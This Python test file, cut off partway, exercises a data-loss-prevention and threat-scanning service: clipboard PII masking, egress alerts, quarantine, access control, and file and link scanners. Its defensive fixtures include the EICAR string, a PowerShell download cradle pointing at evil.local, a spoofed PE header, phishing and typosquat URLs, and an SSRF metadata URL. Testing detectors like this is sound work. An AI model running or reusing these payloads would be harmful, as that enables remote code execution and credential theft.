"""Unit and integration tests for clipboard, network egress, and controlled quarantine."""

from pathlib import Path
from typing import Any

from fastapi.testclient import TestClient

from app.config import get_settings
from app.main import create_app
from dlp_agent.clipboard_monitor import ClipboardMonitor
from dlp_agent.network_monitor import NetworkEgressMonitor, OutboundConnectionInfo
from dlp_ml.pii_detector import make_synthetic_aadhaar


def test_clipboard_monitor_masks_aadhaar_and_deduplicates() -> None:
    aadhaar = make_synthetic_aadhaar("78901234567")
    captured: list[dict[str, Any]] = []
    clip_state = {"text": "   hello world   "}

    monitor = ClipboardMonitor(
        device_id="WIN11-TEST",
        username="rsharma",
        send_fn=lambda payload: (captured.append(payload) or {"alert": {"risk_score": 82}}),
        clipboard_provider=lambda: clip_state["text"],
    )

    # Benign text produces no event
    assert monitor.poll_once() is None
    assert len(captured) == 0

    # Sensitive PII produces masked telemetry once
    clip_state["text"] = f"Employee Aadhaar {aadhaar} and PAN ABCPK1234F"
    monitor.poll_once()
    assert len(captured) == 1
    ev = captured[0]
    assert ev["event_type"] == "clipboard_pii_copy"
    assert ev["source_channel"] == "clipboard"
    assert aadhaar not in ev["redacted_excerpt"]
    assert "ABCPK1234F" not in ev["redacted_excerpt"]

    # Identical clipboard contents are deduplicated
    assert monitor.poll_once() is None
    assert len(captured) == 1


def test_network_egress_monitor_detects_watched_socket_and_burst() -> None:
    captured: list[dict[str, Any]] = []
    conns_state = [
        OutboundConnectionInfo(
            process_name="filezilla.exe",
            pid=4321,
            remote_ip="203.0.113.50",
            remote_port=21,
        )
    ]
    bytes_state = {"sent": 1024}

    monitor = NetworkEgressMonitor(
        device_id="WIN11-TEST",
        username="rsharma",
        watched_apps=["filezilla.exe", "winscp.exe"],
        send_fn=lambda payload: (captured.append(payload) or {"alert": {"risk_score": 70}}),
        burst_bytes_threshold=10_000,
        cooldown_seconds=60.0,
        connection_provider=lambda: conns_state,
        bytes_sent_provider=lambda: bytes_state["sent"],
    )

    monitor.poll_once()
    assert len(captured) == 1
    assert captured[0]["event_type"] == "network_upload_detected"
    assert captured[0]["source_channel"] == "network"
    assert captured[0]["metadata"]["remote_ip"] == "203.0.113.50"

    # Cooldown suppresses duplicate socket alert on next poll, but detects huge outbound burst
    conns_state.clear()
    bytes_state["sent"] = 50_000
    monitor.poll_once()
    assert len(captured) == 2
    assert captured[1]["metadata"]["trigger"] == "outbound_byte_burst"


def test_controlled_quarantine_move_restore_and_path_guard(tmp_path: Path, monkeypatch) -> None:
    protected_dir = tmp_path / "protected_files"
    quarantine_dir = tmp_path / "quarantine_demo"
    outside_dir = tmp_path / "outside"
    protected_dir.mkdir()
    outside_dir.mkdir()

    secret_file = protected_dir / "salary_export.txt"
    secret_file.write_text("CONFIDENTIAL PAYROLL PAN ABCPK1234F", encoding="utf-8")
    outside_file = outside_dir / "system.txt"
    outside_file.write_text("Do not move me", encoding="utf-8")

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "dlp.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(protected_dir))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(quarantine_dir))
    get_settings.cache_clear()

    app = create_app()
    with TestClient(app) as client:
        headers = {"X-API-Key": "test-api-key"}
        # 1. Ingest event for protected file -> generates high/critical alert
        ingest = client.post(
            "/api/v1/events",
            headers=headers,
            json={
                "device_id": "WIN11-TEST",
                "username": "rsharma",
                "event_type": "file_created",
                "source_channel": "protected_folder",
                "file_path": str(secret_file),
                "file_name": secret_file.name,
                "ml_findings": {
                    "pii_entity_counts": {"IN_PAN": 1},
                    "pii_score": 80.0,
                    "pii_findings": [{"entity_type": "IN_PAN", "masked_value": "[REDACTED_PAN]"}],
                    "content_confidential_prob": 0.9,
                    "content_top_terms": ["salary", "confidential"],
                },
                "occurred_at": "2026-12-21T10:00:00Z",
            },
        )
        assert ingest.status_code == 201
        alert_id = ingest.json()["alert"]["id"]

        # 2. Quarantine moves file from protected_dir to quarantine_dir
        q_resp = client.post(
            f"/api/v1/alerts/{alert_id}/action",
            headers=headers,
            json={"action": "quarantine_file", "actor": "admin"},
        )
        assert q_resp.status_code == 200
        q_data = q_resp.json()
        assert q_data["alert"]["status"] == "file_quarantined"
        q_path = Path(q_data["alert"]["evidence"]["quarantine_record"]["quarantined_path"])
        assert not secret_file.exists()
        assert q_path.exists()
        assert q_path.parent == quarantine_dir.resolve()

        # 3. Restore moves file back to protected_dir
        r_resp = client.post(
            f"/api/v1/alerts/{alert_id}/action",
            headers=headers,
            json={"action": "restore_file", "actor": "admin"},
        )
        assert r_resp.status_code == 200
        assert r_resp.json()["alert"]["status"] == "acknowledged"
        assert secret_file.exists()
        assert not q_path.exists()

        # 4. Path outside protected_dirs is rejected with 400
        bad_ingest = client.post(
            "/api/v1/events",
            headers=headers,
            json={
                "device_id": "WIN11-TEST",
                "username": "rsharma",
                "event_type": "file_created",
                "source_channel": "protected_folder",
                "file_path": str(outside_file),
                "file_name": outside_file.name,
                "ml_findings": {
                    "pii_entity_counts": {"IN_PAN": 1},
                    "pii_score": 80.0,
                    "pii_findings": [],
                    "content_confidential_prob": 0.9,
                    "content_top_terms": [],
                },
                "occurred_at": "2026-12-21T10:01:00Z",
            },
        )
        bad_id = bad_ingest.json()["alert"]["id"]
        bad_q = client.post(
            f"/api/v1/alerts/{bad_id}/action",
            headers=headers,
            json={"action": "quarantine_file", "actor": "admin"},
        )
        assert bad_q.status_code == 400
        assert outside_file.exists()

    get_settings.cache_clear()


def test_site_credentials_device_enrollment_and_policy_settings(
    tmp_path: Path, monkeypatch
) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "site_settings.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    app = create_app()
    with TestClient(app) as client:
        reg = client.post(
            "/api/v1/auth/register",
            json={"username": "analyst1", "password": "pass1234"},
        )
        assert reg.status_code == 201
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "analyst1", "password": "pass1234"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. JWT user can enroll a new device directly from the site
        dev = client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "LAPTOP-FIN-02",
                "device_name": "Finance Laptop 02",
                "owner_username": "analyst1",
                "os_platform": "Windows 11",
                "protected_paths": ["./protected_files"],
                "monitored_apps": ["winscp.exe"],
            },
        )
        assert dev.status_code == 200
        assert dev.json()["device_id"] == "LAPTOP-FIN-02"
        assert dev.json()["status"] == "authorized"

        # 2. Create a second analyst account and verify user list omits password hashes
        created_u = client.post(
            "/api/v1/auth/users",
            headers=hdr,
            json={"username": "analyst2", "password": "secondPass", "role": "analyst"},
        )
        assert created_u.status_code == 201
        users = client.get("/api/v1/auth/users", headers=hdr).json()
        assert len(users) == 2
        assert "password_hash" not in users[0]

        # 3. Change password and verify old rejects / new succeeds
        chg = client.post(
            "/api/v1/auth/change-password",
            headers=hdr,
            json={"current_password": "pass1234", "new_password": "newPass99"},
        )
        assert chg.status_code == 200
        assert (
            client.post(
                "/api/v1/auth/login",
                json={"username": "analyst1", "password": "pass1234"},
            ).status_code
            == 401
        )
        assert (
            client.post(
                "/api/v1/auth/login",
                json={"username": "analyst1", "password": "newPass99"},
            ).status_code
            == 200
        )

        # 4. Policy settings returns weights/thresholds without exposing secret strings
        pol = client.get("/api/v1/settings/policy", headers=hdr)
        assert pol.status_code == 200
        pdata = pol.json()
        assert pdata["api_key_configured"] is True
        assert pdata["risk_weights"]["pii"] == 0.45
        assert pdata["severity_thresholds"]["low"] == "35-41"
        assert "test-api-key" not in pol.text
        assert "test-jwt-secret" not in pol.text

    get_settings.cache_clear()


def test_device_pairing_link_and_qr_flow(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "pair.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "adithya", "password": "pass1234"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "adithya", "password": "pass1234"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        pair_resp = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={
                "device_type": "Phone",
                "device_name": "Adithya Phone",
                "owner_username": "adithya",
                "os_platform": "Android",
            },
        )
        assert pair_resp.status_code == 200
        pdata = pair_resp.json()
        assert "/pair/" in pdata["pair_url"]
        assert "<svg" in pdata["qr_svg"]

        landing = client.get(f"/pair/{pdata['token']}")
        assert landing.status_code == 200
        assert "Device Connected to AstraSentinex" in landing.text

        devices = client.get("/api/v1/devices", headers=hdr).json()
        assert any(d["device_id"] == pdata["device_id"] and d["status"] == "authorized" for d in devices)

        bad_landing = client.get("/pair/nonexistent-token")
        assert bad_landing.status_code == 404

        # Non-admin analyst cannot delete connected device (403); admin succeeds
        assert client.delete(f"/api/v1/devices/{pdata['device_id']}", headers=hdr).status_code == 403
        admin_hdr = {"X-API-Key": "test-api-key"}
        del_resp = client.delete(f"/api/v1/devices/{pdata['device_id']}", headers=admin_hdr)
        assert del_resp.status_code == 200
        devices_after = client.get("/api/v1/devices", headers=hdr).json()
        assert all(d["device_id"] != pdata["device_id"] for d in devices_after)
        assert client.delete(f"/api/v1/devices/{pdata['device_id']}", headers=admin_hdr).status_code == 404

    get_settings.cache_clear()


def test_soc_workflows_and_copilot_endpoints(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "soc_wf.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "soclead", "password": "pass1234"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "soclead", "password": "pass1234"},
        ).json()["access_token"]
        jwt_hdr = {"Authorization": f"Bearer {tok}"}
        api_hdr = {"X-API-Key": "test-api-key"}

        wfs = client.get("/api/v1/workflows", headers=jwt_hdr).json()
        assert len(wfs) == 4

        toggled = client.post(
            "/api/v1/workflows/wf_auto_escalate_usb_pii/toggle",
            headers=jwt_hdr,
            json={"enabled": True},
        )
        assert toggled.status_code == 200 and toggled.json()["enabled"] is True

        # Trigger critical USB PII event and verify enabled workflow escalates & increments trigger_count
        aadhaar = make_synthetic_aadhaar("78901234567")
        ingest = client.post(
            "/api/v1/events",
            headers=api_hdr,
            json={
                "device_id": "WIN11-SOC-01",
                "username": "soclead",
                "event_type": "usb_file_created",
                "source_channel": "usb_drive",
                "drive_letter": "E:",
                "file_name": "hr_aadhaar.csv",
                "redacted_excerpt": "CONFIDENTIAL Aadhaar [REDACTED_AADHAAR]",
                "ml_findings": {
                    "pii_entity_counts": {"IN_AADHAAR": 1},
                    "pii_score": 85.0,
                    "pii_findings": [{"entity_type": "IN_AADHAAR", "masked_value": "XXXX-XXXX-1234"}],
                    "content_confidential_prob": 0.9,
                    "content_top_terms": ["aadhaar"],
                },
                "occurred_at": "2026-12-21T12:00:00Z",
            },
        )
        assert ingest.status_code == 201
        aid = ingest.json()["alert"]["id"]
        detail = client.get(f"/api/v1/alerts/{aid}", headers=jwt_hdr).json()
        assert detail["alert"]["status"] == "escalated"

        cop1 = client.post(
            "/api/v1/copilot/ask",
            headers=jwt_hdr,
            json={"question": f"Explain alert #{aid}"},
        )
        assert cop1.status_code == 200
        assert f"Alert #{aid}" in cop1.json()["answer"]
        assert aadhaar not in cop1.text

        cop2 = client.post(
            "/api/v1/copilot/ask",
            headers=jwt_hdr,
            json={"question": "Check devices"},
        )
        assert cop2.status_code == 200
        assert "WIN11-SOC-01" in " ".join(cop2.json()["highlights"])

    get_settings.cache_clear()


def test_file_upload_threat_virus_and_attack_scanner(tmp_path: Path, monkeypatch) -> None:
    import base64
    import io
    import zipfile

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "scanner.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    def b64(raw: bytes) -> str:
        return base64.b64encode(raw).decode("ascii")

    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "scannerop", "password": "pass1234"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "scannerop", "password": "pass1234"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Clean text file -> clean verdict, no alert generated
        clean = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={
                "file_name": "meeting_notes.txt",
                "content_base64": b64(b"Team sync at 10 AM regarding UI colors and icons."),
            },
        )
        assert clean.status_code == 201
        cdata = clean.json()
        assert cdata["verdict"] == "clean"
        assert cdata["threat_score"] < 35
        assert cdata["alert_id"] is None

        # 2. EICAR virus test signature -> malicious (100) + alert persisted DB-first
        eicar = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={
                "file_name": "eicar.txt",
                "content_base64": b64(
                    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
                ),
            },
        )
        assert eicar.status_code == 201
        edata = eicar.json()
        assert edata["verdict"] == "malicious"
        assert edata["threat_score"] == 100
        assert edata["alert_id"] is not None
        assert any(f["rule_id"] == "malware_eicar_test_signature" for f in edata["findings"])

        # 3. Spoofed PE executable disguised as PDF -> binary_extension_mismatch
        spoof = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={
                "file_name": "invoice_2026.pdf",
                "content_base64": b64(b"MZ\x90\x00\x03\x00VirtualAllocEx WriteProcessMemory"),
            },
        )
        assert spoof.status_code == 201
        sdata = spoof.json()
        assert sdata["verdict"] == "malicious"
        assert any(f["rule_id"] == "binary_extension_mismatch" for f in sdata["findings"])

        # 4. PowerShell download cradle + XSS/SQLi attack script -> malicious
        ps_attack = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={
                "file_name": "update_payload.ps1",
                "content_base64": b64(
                    b"powershell -enc SQBFAFgA; IEX(New-Object Net.WebClient).DownloadString('http://evil.local/p')"
                ),
            },
        )
        assert ps_attack.status_code == 201
        assert ps_attack.json()["verdict"] == "malicious"
        assert any(f["rule_id"] == "powershell_obfuscated_cradle" for f in ps_attack.json()["findings"])

        # 5. Zip/Docx containing VBA macro binary (vbaProject.bin) -> malicious
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w") as zf:
            zf.writestr("word/vbaProject.bin", b"macro-bytes-here")
        macro_scan = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={"file_name": "macro_doc.docm", "content_base64": b64(zbuf.getvalue())},
        )
        assert macro_scan.status_code == 201
        assert any(f["rule_id"] == "office_vba_macro" for f in macro_scan.json()["findings"])

        # 6. History lists all scans newest first and links generated alert
        hist = client.get("/api/v1/scanner/history", headers=hdr)
        assert hist.status_code == 200
        items = hist.json()
        assert len(items) == 5
        assert items[0]["file_name"] == "macro_doc.docm"

    get_settings.cache_clear()


def test_history_cleanup_per_feature_and_all_at_once(tmp_path: Path, monkeypatch) -> None:
    import base64

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "cleanup.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "cleanop", "password": "pass1234"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "cleanop", "password": "pass1234"},
        ).json()["access_token"]
        jwt_hdr = {"Authorization": f"Bearer {tok}"}
        api_hdr = {"X-API-Key": "test-api-key"}

        # Seed device + event/alert + workflow counter + file scan
        client.post(
            "/api/v1/devices/enroll",
            headers=jwt_hdr,
            json={"device_id": "DEV-CLEAN-01", "owner_username": "cleanop"},
        )
        client.post(
            "/api/v1/events",
            headers=api_hdr,
            json={
                "device_id": "DEV-CLEAN-01",
                "username": "cleanop",
                "event_type": "usb_file_created",
                "source_channel": "usb_drive",
                "drive_letter": "E:",
                "file_name": "pii.csv",
                "ml_findings": {
                    "pii_entity_counts": {"IN_AADHAAR": 1},
                    "pii_score": 85.0,
                    "pii_findings": [{"entity_type": "IN_AADHAAR", "masked_value": "XXXX-XXXX-1234"}],
                    "content_confidential_prob": 0.9,
                    "content_top_terms": ["aadhaar"],
                },
                "occurred_at": "2026-12-21T14:00:00Z",
            },
        )
        eicar_b64 = base64.b64encode(
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        ).decode("ascii")
        client.post(
            "/api/v1/scanner/scan-file",
            headers=jwt_hdr,
            json={"file_name": "eicar.txt", "content_base64": eicar_b64},
        )

        assert len(client.get("/api/v1/scanner/history", headers=jwt_hdr).json()) == 1
        assert len(client.get("/api/v1/alerts", headers=jwt_hdr).json()) == 2
        assert len(client.get("/api/v1/events", headers=jwt_hdr).json()) == 2

        # RBAC check: analyst gets 403 on history cleanup; admin (X-API-Key) succeeds
        assert client.post("/api/v1/history/cleanup", headers=jwt_hdr, json={"scope": "file_scans"}).status_code == 403

        # Per-feature cleanup: file_scans only
        r_scans = client.post("/api/v1/history/cleanup", headers=api_hdr, json={"scope": "file_scans"})
        assert r_scans.status_code == 200 and r_scans.json()["deleted"]["file_scans"] == 1
        assert client.get("/api/v1/scanner/history", headers=jwt_hdr).json() == []
        assert len(client.get("/api/v1/alerts", headers=jwt_hdr).json()) == 2

        # Per-feature cleanup: alerts only (events preserved)
        r_alerts = client.post("/api/v1/history/cleanup", headers=api_hdr, json={"scope": "alerts"})
        assert r_alerts.status_code == 200 and r_alerts.json()["deleted"]["alerts"] == 2
        assert client.get("/api/v1/alerts", headers=jwt_hdr).json() == []
        assert len(client.get("/api/v1/events", headers=jwt_hdr).json()) == 2

        # All-at-once cleanup: removes remaining events, audit logs, resets workflow counts, keeps devices & user
        client.post(
            "/api/v1/scanner/scan-file",
            headers=jwt_hdr,
            json={"file_name": "eicar2.txt", "content_base64": eicar_b64},
        )
        r_all = client.post("/api/v1/history/cleanup", headers=api_hdr, json={"scope": "all"})
        assert r_all.status_code == 200
        assert client.get("/api/v1/events", headers=jwt_hdr).json() == []
        assert client.get("/api/v1/alerts", headers=jwt_hdr).json() == []
        assert client.get("/api/v1/scanner/history", headers=jwt_hdr).json() == []
        assert client.get("/api/v1/audit-logs", headers=jwt_hdr).json() == []
        assert all(w["trigger_count"] == 0 for w in client.get("/api/v1/workflows", headers=jwt_hdr).json())
        # User & enrolled device remain intact
        assert any(d["device_id"] == "DEV-CLEAN-01" for d in client.get("/api/v1/devices", headers=jwt_hdr).json())

    get_settings.cache_clear()


def test_system_process_and_link_prevention_scanner(tmp_path: Path, monkeypatch) -> None:
    import os

    prot = tmp_path / "protected"
    quar = tmp_path / "quarantine"
    prot.mkdir(parents=True, exist_ok=True)

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "sys_prevent.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(prot))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(quar))
    get_settings.cache_clear()

    # Place a disguised spoofed executable payload inside protected folder (safe from host Defender eating EICAR)
    bad_file = prot / "invoice_dropper.pdf"
    bad_file.write_bytes(b"MZ\x90\x00\x03\x00VirtualAllocEx WriteProcessMemory")

    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "sysop", "password": "pass1234"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "sysop", "password": "pass1234"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. URL/Link prevention checks
        safe_link = client.post(
            "/api/v1/scanner/scan-link",
            headers=hdr,
            json={"url": "https://docs.python.org/3/library/"},
        )
        assert safe_link.status_code == 201 and safe_link.json()["verdict"] == "clean"

        phish_link = client.post(
            "/api/v1/scanner/scan-link",
            headers=hdr,
            json={"url": "https://login.microsoft.com@evil.tk/dropper.ps1?cmd=powershell"},
        )
        assert phish_link.status_code == 201
        pdata = phish_link.json()
        assert pdata["verdict"] == "malicious" and pdata["threat_score"] >= 80
        assert pdata["alert_id"] is not None

        ssrf_link = client.post(
            "/api/v1/scanner/scan-link",
            headers=hdr,
            json={"url": "http://169.254.169.254/latest/meta-data/"},
        )
        assert ssrf_link.status_code == 201 and ssrf_link.json()["verdict"] == "malicious"

        # 2. Full System & Device prevention sweep -> auto-quarantines EICAR file
        sweep = client.post(
            "/api/v1/scanner/system-scan",
            headers=hdr,
            json={
                "auto_quarantine": True,
                "include_processes": True,
                "include_network": True,
                "include_startup": True,
            },
        )
        assert sweep.status_code == 201
        sdata = sweep.json()
        assert sdata["files_scanned"] == 1
        assert sdata["files_quarantined"] == 1
        assert not bad_file.exists()
        assert len(list(quar.glob("*invoice_dropper.pdf"))) == 1
        assert sdata["processes_scanned"] >= 1
        assert sdata["alert_id"] is not None

        # 3. Process prevention enforces admin RBAC & safely blocks protected PIDs
        admin_hdr = {"X-API-Key": "test-api-key"}
        assert client.post("/api/v1/scanner/prevent-process", headers=hdr, json={"pid": os.getpid()}).status_code == 403
        bad_kill = client.post(
            "/api/v1/scanner/prevent-process",
            headers=admin_hdr,
            json={"pid": os.getpid()},
        )
        assert bad_kill.status_code == 400

        # 4. Clean & Secure post-scan workflow: place a clean file + suspicious file, run clean-and-secure
        (prot / "safe_readme.txt").write_text("Quarterly team meeting notes", encoding="utf-8")
        (prot / "stealer.ps1").write_text(
            "powershell -enc SQBFAFgA; IEX(New-Object Net.WebClient).DownloadString('http://evil.local/p')",
            encoding="utf-8",
        )
        clean_res = client.post(
            "/api/v1/scanner/clean-and-secure",
            headers=hdr,
            json={
                "quarantine_malicious": True,
                "terminate_flagged_processes": False,
                "resolve_scan_alerts": True,
                "clear_scan_clutter": False,
            },
        )
        assert clean_res.status_code == 200
        cdata = clean_res.json()
        assert cdata["all_safe"] is True
        assert cdata["files_verified_safe"] == 1
        assert cdata["files_quarantined"] == 1
        assert (prot / "safe_readme.txt").exists()
        assert not (prot / "stealer.ps1").exists()

        # 5. System & Link histories + cleanup (admin required)
        assert len(client.get("/api/v1/scanner/link-history", headers=hdr).json()) == 3
        assert len(client.get("/api/v1/scanner/system-history", headers=hdr).json()) == 1
        assert client.post("/api/v1/history/cleanup", headers=admin_hdr, json={"scope": "all"}).status_code == 200
        assert client.get("/api/v1/scanner/link-history", headers=hdr).json() == []
        assert client.get("/api/v1/scanner/system-history", headers=hdr).json() == []

    get_settings.cache_clear()


def test_real_data_threat_intel_typosquatting_and_embedded_links(tmp_path: Path, monkeypatch) -> None:
    import base64
    import httpx
    from app.threat_intel import (
        lookup_malwarebazaar_hash,
        lookup_urlhaus_url_or_host,
        lookup_virustotal_hash,
    )

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "intel.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    # Verify mocked real threat-intel feed parsers cleanly without external HTTP calls
    def mock_handler(request: httpx.Request) -> httpx.Response:
        if "mb-api.abuse.ch" in str(request.url):
            return httpx.Response(
                200,
                json={"query_status": "ok", "data": [{"signature": "AgentTesla", "tags": ["stealer"]}]},
            )
        if "urlhaus-api.abuse.ch" in str(request.url):
            return httpx.Response(
                200,
                json={"query_status": "ok", "url_status": "online", "threat": "malware_download", "tags": ["exe"]},
            )
        if "virustotal.com" in str(request.url):
            return httpx.Response(
                200,
                json={"data": {"attributes": {"last_analysis_stats": {"malicious": 42, "suspicious": 2}}}},
            )
        return httpx.Response(404)

    with httpx.Client(transport=httpx.MockTransport(mock_handler)) as mock_client:
        mb = lookup_malwarebazaar_hash("a" * 64, client=mock_client)
        uh = lookup_urlhaus_url_or_host("https://bad.example/a.exe", "bad.example", client=mock_client)
        vt = lookup_virustotal_hash("a" * 64, "fake-vt-key", client=mock_client)
        assert mb is not None and mb["malware_family"] == "AgentTesla"
        assert uh is not None and uh["threat"] == "malware_download"
        assert vt is not None and vt["malicious_engines"] == 42

    app = create_app()
    with TestClient(app) as client:
        client.post("/api/v1/auth/register", json={"username": "intelop", "password": "pass1234"})
        tok = client.post("/api/v1/auth/login", json={"username": "intelop", "password": "pass1234"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Official banking/gov URL -> clean, while lookalike/typosquat URLs -> malicious
        ok_gov = client.post("/api/v1/scanner/scan-link", headers=hdr, json={"url": "https://myaadhaar.uidai.gov.in/"})
        assert ok_gov.status_code == 201 and ok_gov.json()["verdict"] == "clean"

        typo = client.post("/api/v1/scanner/scan-link", headers=hdr, json={"url": "https://paypa1.com/signin"})
        assert typo.status_code == 201 and typo.json()["verdict"] == "malicious"
        assert any(f["rule_id"] == "link_brand_typosquatting" for f in typo.json()["findings"])

        kyc_lure = client.post("/api/v1/scanner/scan-link", headers=hdr, json={"url": "https://uidai-aadhaar-verify.com/kyc"})
        assert kyc_lure.status_code == 201 and kyc_lure.json()["verdict"] == "malicious"

        # 2. Uploaded clean-extension file containing embedded typosquatted phishing URL -> flagged
        doc_bytes = b"Please verify KYC today at https://micr0soft.com/account-update before expiry."
        doc_scan = client.post(
            "/api/v1/scanner/scan-file",
            headers=hdr,
            json={"file_name": "hr_notice.txt", "content_base64": base64.b64encode(doc_bytes).decode("ascii")},
        )
        assert doc_scan.status_code == 201
        ddata = doc_scan.json()
        assert ddata["verdict"] == "malicious"
        assert "https://micr0soft.com/account-update" in ddata["embedded_urls"]
        assert any(f["rule_id"] == "file_embedded_phishing_link" for f in ddata["findings"])

    get_settings.cache_clear()


def test_clipboard_malicious_link_quarantine_vault_and_ioc_blocklist(tmp_path: Path, monkeypatch) -> None:
    import httpx
    from app.database import get_db_connection, init_db
    from app.services import register_user, sync_threat_intel_feeds

    prot = tmp_path / "prot"
    quar = tmp_path / "quar"
    prot.mkdir(parents=True, exist_ok=True)
    quar.mkdir(parents=True, exist_ok=True)
    db_file = tmp_path / "vault_ioc.db"

    monkeypatch.setenv("DLP_DATABASE_PATH", str(db_file))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(prot))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(quar))
    get_settings.cache_clear()

    # 1. ClipboardMonitor detects malicious link copied to clipboard -> triggers critical alert on ingest
    captured_clip: list[dict[str, Any]] = []
    mon = ClipboardMonitor(
        device_id="WIN11-CLIP",
        username="rsharma",
        send_fn=lambda payload: (captured_clip.append(payload) or {"ok": True}),
        clipboard_provider=lambda: "Urgent login check https://paypa1.com/signin",
    )
    mon.poll_once()
    assert len(captured_clip) == 1
    clip_ev = captured_clip[0]
    assert clip_ev["event_type"] == "clipboard_malicious_link"
    assert clip_ev["file_name"] == "paypa1.com"

    # Seed an admin JWT user cleanly + test bulk Threat-Intel sync
    init_db(db_file)
    with get_db_connection(db_file) as conn:
        register_user(conn, username="vaultadmin", password="pass1234", role="admin")

        def feed_handler(request: httpx.Request) -> httpx.Response:
            if "urlhaus" in str(request.url):
                return httpx.Response(
                    200,
                    json={"urls": [{"url": "http://c2.badhost.example/bin.exe", "host": "c2.badhost.example", "threat": "Mozi"}]},
                )
            if "mb-api.abuse.ch" in str(request.url):
                return httpx.Response(
                    200,
                    json={"data": [{"sha256_hash": "b" * 64, "signature": "RedLineStealer"}]},
                )
            return httpx.Response(404)

        with httpx.Client(transport=httpx.MockTransport(feed_handler)) as hc:
            sync_res = sync_threat_intel_feeds(conn, actor="vaultadmin", http_client=hc)
            assert sync_res.urlhaus_added == 2
            assert sync_res.malwarebazaar_added == 1

    app = create_app()
    with TestClient(app) as client:
        client.post("/api/v1/auth/register", json={"username": "regularanalyst", "password": "pass1234"})
        analyst_tok = client.post("/api/v1/auth/login", json={"username": "regularanalyst", "password": "pass1234"}).json()["access_token"]
        admin_tok = client.post("/api/v1/auth/login", json={"username": "vaultadmin", "password": "pass1234"}).json()["access_token"]
        a_hdr = {"Authorization": f"Bearer {analyst_tok}"}
        adm_hdr = {"Authorization": f"Bearer {admin_tok}"}
        api_hdr = {"X-API-Key": "test-api-key"}

        # Ingest clipboard malicious link event -> verify critical alert created
        ing = client.post("/api/v1/events", headers=api_hdr, json=clip_ev)
        assert ing.status_code == 201 and ing.json()["alert"]["risk_score"] >= 82

        # 2. Threat-Intel IOC blocklist API + RBAC
        custom_ioc = client.post(
            "/api/v1/threat-intel/iocs",
            headers=a_hdr,
            json={"ioc_type": "domain", "ioc_value": "blocked-c2.example", "malware_family": "CustomC2"},
        )
        assert custom_ioc.status_code == 201
        ioc_id = custom_ioc.json()["id"]

        blocked_scan = client.post(
            "/api/v1/scanner/scan-link",
            headers=a_hdr,
